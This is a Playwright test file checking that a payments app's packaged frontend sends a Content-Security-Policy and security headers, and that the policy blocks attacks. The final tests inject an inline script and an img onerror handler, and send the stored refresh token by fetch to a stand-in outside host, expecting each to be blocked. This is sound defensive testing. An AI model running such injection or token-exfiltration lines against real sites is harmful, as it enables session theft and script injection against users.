import { expect, test } from '@playwright/test';

import { addFunds, goToPayments, openUsdAccount, pay, register, uniqueEmail } from '../support';

/**
 * The Content-Security-Policy served with the packaged frontend (deploy/docker/nginx/security-headers.conf) is the main
 * mitigation for the accepted browser-token-storage trade-off (docs/Security-Model.md section 2). These tests prove it
 * is both QUIET (the real app, through a full journey, triggers no violation - a policy that breaks the app would be
 * switched off) and EFFECTIVE (injected script does not run).
 *
 * The Angular dev server sends no CSP, so these only mean something against the packaged image - they skip themselves
 * otherwise rather than pass vacuously.
 */
test.beforeEach(async ({ request }) => {
  const response = await request.get('/');
  test.skip(
    !response.headers()['content-security-policy'],
    'The frontend is being served without a Content-Security-Policy (the dev server); run against the packaged image.',
  );
});

test('the packaged frontend sends the security headers on the shell', async ({ request }) => {
  const headers = (await request.get('/')).headers();

  expect(headers['content-security-policy']).toContain("script-src 'self'");
  expect(headers['content-security-policy']).toContain("connect-src 'self'");
  expect(headers['content-security-policy']).toContain("frame-ancestors 'none'");
  expect(headers['x-content-type-options']).toBe('nosniff');
  expect(headers['x-frame-options']).toBe('DENY');
  expect(headers['referrer-policy']).toBe('no-referrer');
});

test('a full user journey triggers no CSP violation and no console errors', async ({ page }) => {
  const violations: string[] = [];
  const consoleErrors: string[] = [];
  page.on('console', (message) => {
    if (message.type() === 'error') consoleErrors.push(message.text());
  });
  await page.addInitScript(() => {
    (window as unknown as { __csp: string[] }).__csp = [];
    document.addEventListener('securitypolicyviolation', (event) => {
      (window as unknown as { __csp: string[] }).__csp.push(`${event.violatedDirective} blocked ${event.blockedURI}`);
    });
  });

  await register(page, uniqueEmail('csp'));
  await openUsdAccount(page);
  await addFunds(page, '100');
  await goToPayments(page);
  await pay(page, '10', 'csp journey');
  await expect(page.getByText(/went through/)).toBeVisible();
  await page.reload();
  await expect(page.getByRole('heading', { name: 'Make a payment' })).toBeVisible();

  violations.push(...(await page.evaluate(() => (window as unknown as { __csp: string[] }).__csp)));
  expect(violations).toEqual([]);
  expect(consoleErrors.filter((e) => /content security policy|refused to/i.test(e))).toEqual([]);
});

test('script injected into the page does not run (the policy actually blocks it)', async ({ page }) => {
  await register(page, uniqueEmail('inject'));
  await page.evaluate(() => {
    (window as unknown as { __csp: string[] }).__csp = [];
    document.addEventListener('securitypolicyviolation', (event) => {
      (window as unknown as { __csp: string[] }).__csp.push(event.violatedDirective);
    });
  });

  const ran = await page.evaluate(() => {
    const script = document.createElement('script');
    script.textContent = 'window.__injected = true';
    document.body.appendChild(script);
    return (window as unknown as { __injected?: boolean }).__injected === true;
  });
  const handlerRan = await page.evaluate(
    () =>
      new Promise<boolean>((resolve) => {
        const img = document.createElement('img');
        img.setAttribute('onerror', "window.__handler = true");
        img.src = 'x:invalid';
        document.body.appendChild(img);
        setTimeout(() => resolve((window as unknown as { __handler?: boolean }).__handler === true), 300);
      }),
  );

  expect(ran).toBe(false);
  expect(handlerRan).toBe(false);
  const blocked = await page.evaluate(() => (window as unknown as { __csp: string[] }).__csp);
  expect(blocked.some((directive) => directive.startsWith('script-src'))).toBe(true);
});

test('the page cannot send data to another origin (connect-src is self)', async ({ page }) => {
  await register(page, uniqueEmail('exfil'));

  const result = await page.evaluate(async () => {
    try {
      await fetch('https://example.com/collect', { method: 'POST', body: sessionStorage.getItem('pp.refreshToken') ?? 'none', mode: 'no-cors' });
      return 'sent';
    } catch {
      return 'blocked';
    }
  });

  expect(result).toBe('blocked');
});
